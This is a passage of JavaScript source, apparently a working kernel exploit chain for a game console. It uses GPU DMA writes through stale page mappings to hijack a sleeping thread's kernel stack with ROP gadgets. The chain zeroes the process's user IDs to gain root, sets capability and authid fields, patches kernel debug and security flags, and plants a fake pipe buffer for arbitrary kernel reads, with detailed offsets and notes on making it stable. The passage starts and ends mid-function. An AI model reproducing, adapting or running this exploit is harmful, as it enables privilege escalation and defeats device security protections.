    // save slots itself.
    const g = (v) => v + SLIDE;
    const ENTRY = NULLBODY ? [
      g(RA_SELTDWAIT),                         // [S+0xa0] = 0x8094c6a2 (REAL sleepq_wait_sig RA): plant-reliability probe. No pivot, no body; thread returns normally IFF the upper-frame GPU-write lands correctly.
    ] : NOHIJACK ? [
      g(0xffffffff80e472c7n),                  // [S+0x30] = ORIGINAL return addr (jmp 0x80e473bd epilogue): no hijack, thread returns normally. Tests fire mechanics only.
    ] : CLOBTEST ? [
      g(0xffffffff80e472c7n),                  // [S+0x30] = ORIGINAL RA (resumes directly, no body exec)
      0xdead38dead38deadn, 0xdead40dead40deadn, 0xdead48dead48deadn, // [S+0x38/0x40/0x48] junk ("dead" F-locals)
      0xdead50dead50deadn, 0xdead58dead58deadn, // [S+0x50]=junk rbx, [S+0x58]=junk r12 — 6-cell junk, STILL direct-resume (no body). CRASH => [S+0x58] junk fatal (deref). SURVIVE => cells OK, body-exec is the crash.
    ] : [
      // LITERAL-C pivot (FrameK1/K2 K=0x78 + PivotDesign): mi_switch ret pops [S+0x30]=G_POPRSP; pop rsp<-[S+0x38]=C;
      // ret<-[C]=BODY[0] => rsp=C+8 at BODY[0]. Clobbers ONLY [S+0x30]/[S+0x38] (dead F-locals); [S+0x50]/[S+0x58] stay
      // PRISTINE (= the hijacked thread's own saved rbx/r12 seltd-ptr => seltdwait deref SAFE). C patched by poc_run2.
      g(G_POPRSP),                             // [S+0x30] pop rsp <- [S+0x38]=C
      C_MAGIC,                                 // [S+0x38] = C (= S-0x400, patched per-fire by poc_run2)
    ];                                         // => rsp=C+8 at BODY[0]; [S+0x40..0x58] PRISTINE (dead locals + saved rbx/r12)
    const BODY = REJOINEX ? [
      // WallA REJOIN-EXACT (ABSOLUTE, K-drift-proof survival test): the pivot landed us on C; restore [S+0x30] via an
      // ABSOLUTE addr (G_POPRAX, NOT rsp-relative G_LEARAX), then G_POPRSP to an ABSOLUTE S_VA+0x30 => rsp=S+0x30 =>
      // ret <-[S+0x30]=0x80e472c7 => F's REAL epilogue 0x80e473bd restores r12/r13=TD/r14/r15/rbx from coherent
      // [S+0x50..0x78] => _sleep thread_unlock (balances critnest/IF) => natural resume. NO ucred write (isolates
      // the re-park). poc_run2 patches AX30_MAGIC=S_VA-0x30, RSP30_MAGIC=S_VA+0x30. SURVIVE => Wall A passable.
      g(G_POPRAX), AX30_MAGIC,                  // [0..1] rax = S_VA-0x30 (absolute)
      g(GPC), g(0xffffffff80e472c7n), g(GST),   // [2..4] *(rax+0x60)=*(S+0x30) = 0x80e472c7 (undo pivot's G_POPRSP)
      g(G_POPRSP), RSP30_MAGIC,                 // [5..6] rsp = S_VA+0x30 ; ret <-[S+0x30]=0x80e472c7 -> F epilogue
    ] : MINPOST ? [
      // #1 CONCEPT TEST (clean-return ONLY, no elevation): body runs POST-unlock (reached via natural [S+0x30]=0x80e472c7
      // unwind to _sleep ret @0x80e47170, then the hijacked [ROFF]=0x8094c6a2 RA pivots here). Restore [ROFF]=0x8094c6a2
      // and ret -> seltdwait continues (r13=TD, r12, rbp all pristine). SURVIVE => post-unlock hijack works; add elevation.
      g(G_POPRAX), ROFFM1_MAGIC, g(GPC), g(RA_SELTDWAIT), g(GST),       // [0..4] rax=ROFF_VA-0x60; *(ROFF_VA)=0x8094c6a2+slide (restore hijacked RA)
      // [S+0xa8] FIX (PostUnlockResume): kern_select cleanup @0x8094c703 does mov rax,[rbp-0x50]=[S+0xa8]; mov r12,[rax+0x20];
      // call r12 — but the pivot clobbered [S+0xa8] with C. Rather than restore the (stale-GPU-read) selops ptr, plant the
      // dead-selfd sentinel into [S+0xb8]=[rbp-0x40] so the check @0x8094c6f7 (lea rax,[0xffffffff837788f8]; cmp; jz 0x8094c725)
      // SKIPS the selops deref+call entirely. Costs one leaked selfd/fire; survival-safe.
      g(G_POPRAX), SPB8M1_MAGIC, g(GPC), g(0xffffffff837788f8n), g(GST), // [5..9] *([S+0xb8])=dead-selfd sentinel (+slide)
      g(G_POPRAX), 0n,                                             // [10..11] eax=0 (clean select return; nonzero => EINTR path). r12/r13 untouched by body.
      g(G_POPRSP), ROFF_MAGIC,                                     // [12..13] rsp=ROFF_VA; ret<-[ROFF_VA]=0x8094c6a2 -> sleepq_wait_sig caller (rsp=ROFF_VA+8 natural)
    ] : RESUMEONLY ? [
      // DEEPER ISOLATION: pivot -> restore [S+0x30]=0x80e472c7 -> re-park. NO clobber-restore (r12/[S+0x58] only
      // matters on seltdwait's signal path), NO sentinel, NO ucred. Delta law: G_LEARAX@i => rax=S-0x3f0+8*i. C=S-0x400.
      g(G_LEARAX), g(GPC), 0x3c0n, g(GADD),    // [0..3]  rax = S-0x3f0 + 0x3c0 = S-0x30
      g(GPC), g(0xffffffff80e472c7n), g(GST),  // [4..6]  *(S-0x30+0x60)=*(S+0x30) = 0x80e472c7 (undo pivot's G_LEARAX; natural RA the mi_switch-ret pops; lands rsp=S+0x38 natural)
      g(G_LEARAX), g(GPC), 0x3e0n, g(GADD),    // [7..10] rax = S-0x3b8 + 0x3e0 = S+0x28
      g(G_RAX2RBP),                            // [11] rbp = S+0x28
      g(G_RESUME),                             // [12] rsp=S+0x28; pop rbp<-[S+0x28]; ret<-[S+0x30]=0x80e472c7; rsp=S+0x38 (natural) -> epilogue 0x80e473bd -> userland
    ] : SFREAD ? [
      // READ-PROOF (the old SFREAD exfil was BROKEN: GPC 0xNNN clobbered rcx before GST => it stored the
      // offset constant, not the kernel value - that is why it "came back 0"). Correct exfil: GST's own +0x60
      // displacement reaches a dead chain slot, so NO gadd is needed and rcx (the read value) survives.
      // Read a KNOWN .text qword *(0xffffffff80e47100)=0xe8535641e5894855 (slide-invariant content) and land
      // it at BODY slot 18 = C+0x90 = DST page 0x3148. Match there == arbitrary kernel read proven.
      g(G_POPRAX), g(0xffffffff80e47100n), g(GDEREF), // [0..2] rax = *(0x80e47100+slide)  [known .text qword]
      g(G_RAXRCX),                                     // [3] rcx = value (preserved; no gadd follows)
      g(G_LEARAX),                                     // [4] rax = &slot[6] = C+0x30
      g(GST),                                          // [5] *(rax+0x60) = *(C+0x90) = slot[18] = value
      g(G_LEARAX), g(GPC), 0x438n, g(GADD), g(G_RAX2RBP), g(G_POPRAX), 0n, g(G_RESUME), // [6..13] resume (idx 6, delta 0x478-(6+2)*8=0x438)
      0n, 0n, 0n, 0n, 0xdeadn,                         // [14..18] dead pad; slot 18 = exfil landing (0xdead if ROP never ran)
    ] : MINBODY ? [
      // CLEAN-RESUME disposal + [S+0x50]/[S+0x58] PRISTINE-RESTORE (ClobberRestoreImpl 2026-12-14). The real ENTRY
      // pivot clobbers [S+0x50] (G_RAX2RBP's push rax) and [S+0x58] (=G_RESUME VA); the mi_switch epilogue
      // 0x80e473bd then pops rbx<-[S+0x50] and r12<-[S+0x58] (r12 is FATAL as garbage: it reaches seltdwait).
      // Restore BOTH to their pristine saved values (poc_run2 patches SP58_MAGIC/SP50_MAGIC in WBUF with this
      // reclaim's DST[0x3508]=rbx / DST[0x3510]=r12) BEFORE the epilogue runs. Then restore [S+0x30]=0x80e472c7
      // and resume at rsp=S+0x28 -> 0x80e472c7 jmp epilogue -> wrapper thread_unlock -> kern_select -> userland.
      // r13(TD)/r14/r15/rbp are restored pristine by the epilogue from [S+0x60..0x78]. C=S-0x400, rsp=C+8 at [0].
      // Tail law: G_LEARAX@i => rax=S-0x3f0+8*i; GADD delta = (T-S)+0x3f0-8*i.
      // SENTINEL REMOVED: writing [S+0x40]=0xC0DE is the prime canary suspect (scs frame local skipped by add rsp,0x18;
      // may be a __stack_chk canary => clobber => __stack_chk_fail panic). Body now ONLY restores [S+0x30] + re-parks.
      g(G_LEARAX), g(GPC), 0x3c0n, g(GADD),    // [0..3]   rax = S-0x30  (S-0x3f0 + 0x3c0)
      g(GPC), g(0xffffffff80e472c7n), g(GST),  // [4..6]   *(S-0x30+0x60)=*(S+0x30) = 0x80e472c7 (undo pivot's G_POPRSP)
      g(G_LEARAX), g(GPC), 0x3e0n, g(GADD),    // [7..10]  rax = S+0x28  (S-0x3b8 + 0x3e0)
      g(G_RAX2RBP),                            // [11] rbp = S+0x28
      g(G_RESUME),                             // [12] re-park; epilogue pops PRISTINE rbx<-[S+0x50]/r12<-[S+0x58] -> userland
    ] : [
      // === ClobberRestoreImpl 2026-12-14: td_oncpu LANDMINE FIX REVERTED + ucred elevation + [S+0x50]/[S+0x58] restore ===
      // The td_oncpu=NOCPU "fix" (old Phases A/B/B2 + GSAVE/STORE_DW) was REFUTED by WakeupIpiTiming: cpu_switch
      // tail 0x808c21f8 restores td_oncpu:=curcpu BEFORE the hijack ret, and the only td_oncpu->IPI consumer
      // 0x80d2cf6c guards NOCPU => no landmine. Phases A/B/B2 and the G0 path are gone. The REAL crash cause
      // (NOHIJACK-proven on-console) is the post-fire resume skipping mi_switch's tail + leaving the select
      // selfd/seltd cleanup unrun — cured by the StableEpilogue tail below (full 11-qword window restore + 0x80e32b24).
      // r15!=TD at the hijack ret, so DON'T use G0; TD = *(S+0x60) (saved r13), re-fetched before each use. C=S-0x400.
      // -- Phase C: rax = TD = *(S+0x60), then ucred --
      g(G_LEARAX), g(GPC), 0x450n, g(GADD), g(GDEREF),  // [0..4]   rax=S-0x3f0 ; +0x450=S+0x60 ; rax=*(S+0x60)=TD
      g(GPC), 0x140n, g(GADD), g(GDEREF),               // [5..8]   rax=TD+0x140 ; rax=*(..)=ucred
      g(GPC), 0x60n, g(GADD),                           // [9..11]  rax=ucred+0x60
      g(GPC), 0x4000000000000000n, g(GOR),              // [12..14] *(ucred+0x60)|=1<<62  => CAP-62 SET ; rax=ucred+0x60
      // AUTHID: *(ucred+0x58)=0x480100000000002c (GST writes [rax+0x60]; rax=ucred-0x08)
      g(GPC), 0xFFFFFFFFFFFFFF98n, g(GADD),             // [15..17] rcx=-0x68 ; rax=ucred-0x08
      g(GPC), 0x480100000000002cn, g(GST),              // [18..20] *(ucred+0x58)=authid ; rax=ucred-0x08
      // ROOT (kR/W proof): zero cr_uid(0x04)+cr_ruid(0x08) => getuid()==0 (GST qword zeroes 0x04..0x0b; rax=ucred-0x5c)
      g(GPC), 0xFFFFFFFFFFFFFFACn, g(GADD),             // [21..23] rcx=-0x54 ; rax=ucred-0x5c
      g(GPC), 0n, g(GST),                               // [24..26] *(ucred+0x04)=0 => cr_uid=cr_ruid=0  ROOT
      // DEBUG SETTINGS (jailbreak proof): the ROP runs in kernel mode, so GOR/GST patch securityFlags
      // (14.22 VA 0xffffffff81c94064, DebugSettings agent: 138-ref port-verified) DIRECTLY - no post-elevation
      // syscall needed (sc573 is nosys on 14.00; mdbg exposes no kernel-range write). Same single batch.
      // securityFlags(debug) writes — gated off until cap62+root+RE-PARK survival is proven (then flip SFWRITES).
      ...(SFWRITES ? [
      g(G_POPRAX), g(0xffffffff81c94064n), g(GPC), 0x04n, g(GOR),                 // *(SF+0x00)|=0x04  QA-flags-VALID master gate
      g(G_POPRAX), g(0xffffffff81c94028n), g(GPC), 0xFFFFFFFFFFFFFFFFn, g(GST),   // *(SF+0x24)=FF.. qaFlags[0..7]
      g(G_POPRAX), g(0xffffffff81c94030n), g(GPC), 0xFFFFFFFFFFFFFFFFn, g(GST),   // *(SF+0x2C)=FF.. qaFlags[8..15]
      ] : []),
      // === StableEpilogue 2026-12-17 (spec §2 — the hard-lock cure; REPLACES the old 0x80e472c7/G_RESUME re-park) ===
      // The old re-park bounced into sleepq_catch_signals partway (0x80e472c7), SKIPPING mi_switch's sched-accounting
      // tail; worse, forcing the resume left the select selfd/seltd cleanup unrun => dangling-selfd UAF => delayed
      // HARD-LOCK. Fix = restore the FULL 11-qword window [S+0x30..S+0x80] INCLUSIVE and replay the TRUE natural wake.
      //  - Correction A (off-by-one): [S+0x80]=0x80e4710c+slide is a LIVE RA (ret @0x80e473ce consumes it on the
      //    unwind). Restore ALL 11 (not "10 / [S+0x30..S+0x80)"). The ENTRY plant writes only [S+0x30]/[S+0x38]
      //    (0x10) so nothing >=[S+0x80] is clobbered, but we save+restore it anyway (belt-and-suspenders).
      //  - Correction B (r13): r13=curthread is delivered by restoring [S+0x60] (INSIDE the window) — the natural
      //    pop r13<-[S+0x60] @0x80e473c7 reloads it before any use; no out-of-scope pop-r13 gadget needed. (And
      //    cpu_switch already ran at the live wake, so r13 is also still live in-register; the body touches no r13.)
      //  - Correction A resume: pop rsp<-S (0x8049974a); ret pops the PRISTINE [S]=0x80e32b24+slide => rsp=S+8 =>
      //    FULL mi_switch tail -> sleepq_catch_signals -> kern_select selfd cleanup -> userland. UAF cured, re-park.
      //  - Correction C: body+restore+resume run with IF=0 holding the spin thread-lock => branch/fault/lock/sti-free.
      //    All gadgets .text delta-0. Index-INDEPENDENT (absolute S-base) => SFWRITES shift needs no delta recompute.
      // poc_run2 patches SVA_M30_MAGIC=S-0x30, SVA_MAGIC=S, SAVEDk=DST[0x34e8+8k] (pristine window). C=S-0x400.
      // [S+0x40] (window k=2) is a dead F-local SKIPPED by `add rsp,0x18` on the unwind => it carries the 0xC0DE
      // body-ran marker (HITGATE SENT) instead of its don't-care original; the other 10 restore to pristine.
      g(G_POPRAX), SVA_M30_MAGIC,                               // rax = S-0x30 (absolute; patched per-fire)
      g(GPC), (SAVED_BASE | 0n), g(GST),                        // [S+0x30] = saved0 (=0x80e472c7+slide, sole control cell; plant clobbered it)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 1n), g(GST), // rax=S-0x28 ; [S+0x38] = saved1 (dead local; plant left C here)
      g(GPC), 0x8n, g(GADD), g(GPC), 0xC0DEn, g(GST),           // rax=S-0x20 ; [S+0x40] = 0xC0DE body-ran marker (dead local, add-rsp-skipped)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 3n), g(GST), // rax=S-0x18 ; [S+0x48] = saved3 (dead local)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 4n), g(GST), // rax=S-0x10 ; [S+0x50] = saved4 (pristine rbx)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 5n), g(GST), // rax=S-0x08 ; [S+0x58] = saved5 (pristine r12)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 6n), g(GST), // rax=S      ; [S+0x60] = saved6 (=curthread/TD; natural pop r13<-[S+0x60] => Correction B)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 7n), g(GST), // rax=S+0x08 ; [S+0x68] = saved7 (pristine r14)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 8n), g(GST), // rax=S+0x10 ; [S+0x70] = saved8 (pristine r15)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 9n), g(GST), // rax=S+0x18 ; [S+0x78] = saved9 (pristine rbp)
      g(GPC), 0x8n, g(GADD), g(GPC), (SAVED_BASE | 10n), g(GST),// rax=S+0x20 ; [S+0x80] = saved10 (=0x80e4710c+slide, LIVE RA; Correction A off-by-one)
      g(G_POPRSP), SVA_MAGIC,                                   // rsp = S (absolute) ; ret pops PRISTINE [S]=0x80e32b24+slide => rsp=S+8 => full natural wake
    ];
    for (let i = 0; i < ENTRY.length; i++) c.push(st(WBUF + BigInt(i * 8), ENTRY[i]));
    for (let i = 0; i < BODY.length; i++) c.push(st(WBUF + 0x100n + BigInt(i * 8), BODY[i]));
    // write 1: entry pivot -> [S+0x30]
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, P + WOFF + 0x30n));
    c.push(st(CMDW + 0x18n, BigInt(ENTRY.length * 8)));
    // write 2: C body -> [C] = [S-0x400]
    c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW2 + 0x08n, WBUF + 0x100n));
    c.push(st(CMDW2 + 0x10n, P + WOFF - 0x400n));
    c.push(st(CMDW2 + 0x18n, BigInt(BODY.length * 8)));
  } else if (WRITEPATH) {
    // WRITE packet in CMDW: src=WBUF, dst=P+WOFF, size=8 (separate buffer => no clobber by read packet)
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, (DUALMAP ? VICTIM2 : P) + WOFF));   // write via GPU_W stale PTE (victim2)
    c.push(st(CMDW + 0x18n, 8n));
  }
  if (PCBWRITE) {
    // PCBWRITE Phase-2a: sentinel GPU-write into the UNUSED kstack (frame 0x1000; below the sleep rsp ~0x35xx =>
    // never read by the thread => behavior-neutral). The main read (ioc) runs AFTER => DST[0x1000] should == sentinel.
    c.push(st(WBUF + 0x00n, 0xcafebabedeadbeefn));
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, P + 0x1000n));   // dst = P+unused (set_attr flip makes P GPU_W)
    c.push(st(CMDW + 0x18n, 8n));
  }
  // READ packet in CMD: src=P, dst=DST, size=DMALEN
  c.push(st(CMD + 0x00n, (dmah << 32n) | header));
  c.push(st(CMD + 0x08n, P));
  c.push(st(CMD + 0x10n, DST));
  c.push(st(CMD + 0x18n, BigInt(DMALEN)));
  if (WRITEPATH) c.push(iocw);               // WRITEPATH write (PCBWRITE write moved to BATCH2/poc_run2: GPU_W flip needs a pass to propagate)
  if (!SFREAD || !DOFIRE) c.push(ioc);       // read before wake (leak pass reads S here; !SFREAD fire too; NOWAKE: read captures the reclaimed frame)
  // WAKE-GATE (ReliabilityGate) + PLANT-GATE SPLIT: BATCH1 keeps only the mprotect flip (LATEGPUW) + GPU
  // read (ioc) + the harmless CPU-built CMDW/CMDW2/WBUF packet contents. The plant submits (iocw/iocw2 on a
  // /dev/gc fd) AND the wake both happen in BATCH2 (poc_run2, boot.js pass 3), ONLY on the CLEAN path. On
  // NOFRAME, poc_run2 returns [] => no open/plant, no wake => no page-table corruption, no panic.
  if (SFREAD && DOFIRE) c.push(ioc);         // SFREAD fire: read AFTER wake+dwell => captures the ROP's exfil
  // FORK PROBE (Groom B gate): LAST in the batch so the GPU ops already ran once; parent stores pid, a (blocked) fork stores -1.
  if (FORKTEST) c.push(sc(SYS_FORK, [], { store_abs: [DIAG + 0x840n] }));
  return c;
}

// BATCH 2 (boot.js pass 3, same in-loop c1 / boot depth; NOT poc_main: native_sequence at poc_main depth
// hard-faults, SYSTEST-confirmed). Reads DST[0x34b8]/[0x34e8] (written by BATCH1's GPU read) and fires the
// bare pipe-wake ONLY on a CLEAN current-boot select frame; on NOFRAME it returns [] (no wake, no panic).
function poc_run2() {
  if (IMOGROW) return null;   // v1 go/no-go: skip the FLOODREAD BATCH2 (its BATCH1 setup was skipped); pass 3 becomes a harmless getpid so the loop completes and poc_main runs the IMOGROW readback
  if (FLOODREAD) {
    // KEYSTONE: fake pipe_buffer{buffer=CHOSEN_VA} -> P+0x1000; overwrite the parked thread's saved-rbx cell with
    // fakeKVA(=pageBase+0x1000); close(wfd) EOF-wakes; the one landed thread's pipe_read copyouts CHOSEN_VA (0x40
    // bytes) into RDBUF. Proves addressable arbitrary kernel READ. Self-locating (no hardcoded 0x36a8).
    const t = native_context.targets;
    const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
    const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });
    const d = Number(DST), M = 0xffffffffffffffffn;
    const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
    const bb = (o) => BigInt('0x' + qq(o));
    const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

    function locate_pipe_frame(bb) {
      const MM = 0xffffffffffffffffn;
      const heap = (p) => (p >> 48n) === 0xffffn && ((p >> 40n) & 0xffn) >= 0x80n && ((p >> 40n) & 0xffn) <= 0x9fn;
      const ksk = (p) => p >= 0xffffff8000000000n && p < 0xffffffa000000000n;
      const FLAGS = 0x0000104c00000000n;
      let Foff = -1;
      for (let o = 0; o + 0x28 <= DMALEN; o += 8) {
        if ((bb(o) >> 32n) === 0x104cn) { const rp = bb(o + 0x20); if (bb(o + 0x08) === rp && heap(rp)) { Foff = o; break; } }
      }
      if (Foff < 0) return null;
      const rp = bb(Foff + 0x20);
      const kps = [];
      for (let o = 0; o + 8 <= DMALEN; o += 8) { const v = bb(o); if (ksk(v)) kps.push([o, v]); }
      const tally = new Map();
      for (let i = 0; i < kps.length; i++) for (let j = 0; j < kps.length; j++) {
        const pb = (kps[i][1] - BigInt(kps[j][0])) & MM; let cur = kps[i][1], steps = 0;
        for (; steps < 6; steps++) { const no = Number((cur - pb) & MM); if (no < 0 || no + 8 > DMALEN) break;
          const nx = bb(no); if (!ksk(nx) || (nx & MM) <= (cur & MM)) break; cur = nx; }
        if (steps >= 3) { const k = pb.toString(); const e = tally.get(k) || [pb, 0]; e[1]++; tally.set(k, e); }
      }
      let pageBase = 0n, agree = 0;
      for (const [, e] of tally) if (e[1] > agree) { pageBase = e[0]; agree = e[1]; }
      if (pageBase === 0n) return null;
      const fakeKVA = (pageBase + 0x1000n) & MM;
      const targetGVA = P + BigInt(Foff) + 0x20n;
      return { Foff, pageBase, rp, fakeKVA, targetGVA, agree };
    }

    const loc = locate_pipe_frame(bb);
    if (!loc || SLIDE === 0n) { beacon('FLOODREAD', 'ABORT loc=' + (!!loc) + ' SLIDE=0x' + SLIDE.toString(16)); flush_beacons(); return []; }
    beacon('FLOODREAD', 'LOC Foff=0x' + loc.Foff.toString(16) + ' pageBase=0x' + (loc.pageBase & 0xffffffffffffn).toString(16)
      + ' rp=0x' + (loc.rp & 0xffffffffffffn).toString(16) + ' fakeKVA=0x' + (loc.fakeKVA & 0xffffffffffffn).toString(16)
      + ' targetGVA=0x' + loc.targetGVA.toString(16) + ' agree=' + loc.agree); flush_beacons();

    const mkib = (cmdbuf) => { const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7); const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg; };
    const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
    const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW)]);
    const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW2)]);
    const iocR = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMD)]);                     // DIAG: post-write re-read P->DST

    const c = [];
    for (let i = 0; i < 0x100; i += 8) c.push(st(WBUF + BigInt(i), 0n));            // scrub BATCH1 residue
    c.push(st(WBUF + 0x00n, 0x0000000000000040n));                                  // cnt=0x40 | in=0
    c.push(st(WBUF + 0x08n, 0x0000400000000000n));                                  // out=0 | size=0x4000
    c.push(st(WBUF + 0x10n, (0xffffffff80a10250n + SLIDE) & M));                    // buffer = CHOSEN_VA (pipe_read prologue, slid)
    c.push(st(WBUF + 0xe8n, loc.rp));                                               // pipe_pair = REAL rpipe (mtx-unlock owner gate)
    c.push(st(WBUF + 0xf0n, 0x0000000100000000n));                                  // state=0 | busy=1
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));                                                 // src
    c.push(st(CMDW + 0x10n, P + 0x1000n));                                          // dst (kernel: fakeKVA)
    c.push(st(CMDW + 0x18n, 0x100n));                                               // len
    c.push(st(WBUF + 0x100n, loc.fakeKVA));                                         // src qword for WRITE B
    c.push(st(CMDW2 + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW2 + 0x08n, WBUF + 0x100n));                                       // src = &fakeKVA
    c.push(st(CMDW2 + 0x10n, loc.targetGVA));                                       // dst = P + Foff + 0x20 (saved rbx)
    c.push(st(CMDW2 + 0x18n, 8n));                                                  // len = 8
    c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }, { to: iocR, arg: 0 }] }));
    c.push(iocW);                                                                   // plant fake pipe -> P+0x1000
    c.push(iocW2);                                                                  // corrupt rbx cell -> P+Foff+0x20
    c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 100000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // settle
    c.push(sc(SYSCALL.close, [PIPEFD + 1]));                                        // EOF wake: landed thread copyouts, others EOF-return 0
    c.push(st(TSBUF + 0x08n, 300000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // dwell: let copyout complete
    c.push(iocR); c.push(st(TSBUF + 0x08n, 60000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // DIAG: re-read P->DST post-write so poc_main sees if WRITE A/B landed
    loc_floodread = loc;                                                            // DIAG: expose Foff to poc_main
    return c;
  }
  if (PCBWRITE) {
    // BATCH2 (pass 3): the GPU_W set_attr flip from BATCH1 (pass 2) has now propagated a full pass. Re-write the
    // sentinel -> P+0x1000 (CMDW packet built in BATCH1), GPU-settle, then re-read P->DST so poc_main sees the
    // post-write frame. Validates arbitrary-offset GPU-write before the fake-pipe + target-cell corruption.
    const t = native_context.targets;
    const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
    const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });
    const mkib = (cmdbuf) => { const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7); const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg; };
    // STEP1 FD FIX (FloodWriteImplPlan): the gc submit ioctls ran against literal fd 0 (no DMA). Open /dev/gc and
    // forward the gc fd into both ioctls' arg0, mirroring the FIRE tail. This alone makes the sentinel write land.
    const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
    const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMDW)]);   // fd 0 placeholder; forward patches arg0 to gc fd
    const iocR = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMD)]);
    const c = [];
    c.push(st(WBUF + 0x00n, 0xcafebabedeadbeefn));                 // sentinel source (WBUF persists from BATCH1)
    c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocR, arg: 0 }] }));
    c.push(iocW);                                                  // GPU-write WBUF -> P+0x1000 (packet from BATCH1)
    c.push(st(TSBUF + 0x00n, 0n)); c.push(st(TSBUF + 0x08n, 60000000n)); c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));  // GPU-settle: write lands
    c.push(iocR);                                                  // re-read P -> DST (post-write) for poc_main
    return c;
  }
  if (!TERMTEST || !DOFIRE || NOWAKE) return [];
  const d = Number(DST);
  const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
  const bb = (o) => BigInt('0x' + qq(o));
  // Two-point CLEAN gate using slots the BATCH1 plant does NOT overwrite: [S]=0x34b8 (mi_switch RA) and
  // [S+0x80]=0x3538 (wrapper RA 0x80e4710c). BUG FIX (NoframePlantMechanism): the old check used [S+0x30]=0x34e8
  // which the ENTRY plant overwrites with G_LEARAX => it ALWAYS failed => gate was ALWAYS MISS => wake never fired
  // even on a CLEAN reclaim. The ENTRY plant covers only [S+0x30..0x58]; [S]=0x34b8 and [S+0x80]=0x3538 are pristine.
  const wantS    = (0xffffffff80e32b24n + SLIDE) & 0xffffffffffffffffn;   // [S] mi_switch saved RA
  const wantSP80 = (0xffffffff80e4710cn + SLIDE) & 0xffffffffffffffffn;   // [S+0x80] wrapper return (NOT planted-over)
  const sVal = bb(0x34b8), sp80 = bb(0x3538);
  const clean = sVal === wantS && sp80 === wantSP80;
  if (!clean) {
    beacon_sync('FIRE', 'BATCH2 gate=MISS -> wake SKIPPED (S=' + sVal.toString(16) + ' wantS=' + wantS.toString(16) + ' SP80=' + sp80.toString(16) + ' wantSP80=' + wantSP80.toString(16) + ')');
    return [];
  }
  beacon_sync('FIRE', 'BATCH2 gate=CLEAN|S=' + sVal.toString(16) + ' -> planting then firing wake');
  // PRISTINE-RESTORE patch (ClobberRestoreImpl 2026-12-14): the real ENTRY pivot clobbers [S+0x50]/[S+0x58];
  // the clean-resume tail restores them, but the pristine saved rbx/r12 are PER-RECLAIM (different every clean
  // hit) so they can't be baked at BATCH1. Read them from THIS reclaim's GPU-read frame — DST[0x3508]=[S+0x50]=
  // saved rbx, DST[0x3510]=[S+0x58]=saved r12 — and overwrite the tail's SP50_MAGIC/SP58_MAGIC placeholders in
  // WBUF (the GST rcx-source cells). Scan the WBUF body region (WBUF+0x100..) rather than hardcoding cell indices
  // so it self-heals across MINBODY/ROOT/SFWRITES layout changes. The GPU plant (iocW2) then copies the real
  // values onto the kstack, so the epilogue 0x80e473bd pops the PRISTINE rbx/r12 instead of pivot garbage.
  // Scan the WBUF body region (read-only: read32 reaches user mmaps; write64 would throw 'outside stage arena'
  // because WBUF is a fixed mmap, NOT the stage heap). Collect {off,val} pairs; the actual restore is done with
  // st() store_rax ROP descriptors pushed at the FRONT of plan2 (store_rax CAN write WBUF — BATCH1 writes it that
  // way), firing BEFORE the plant so iocW2 DMA-copies the pristine rbx/r12 onto the kstack.
  const restore_pairs = [];
  let roffTarget = null;
  {
    // LITERAL-C pivot: ENTRY[1]=C_MAGIC @ WBUF+8 => C = S-0x400. StableEpilogue ROOT body also patches SVA_M30_MAGIC
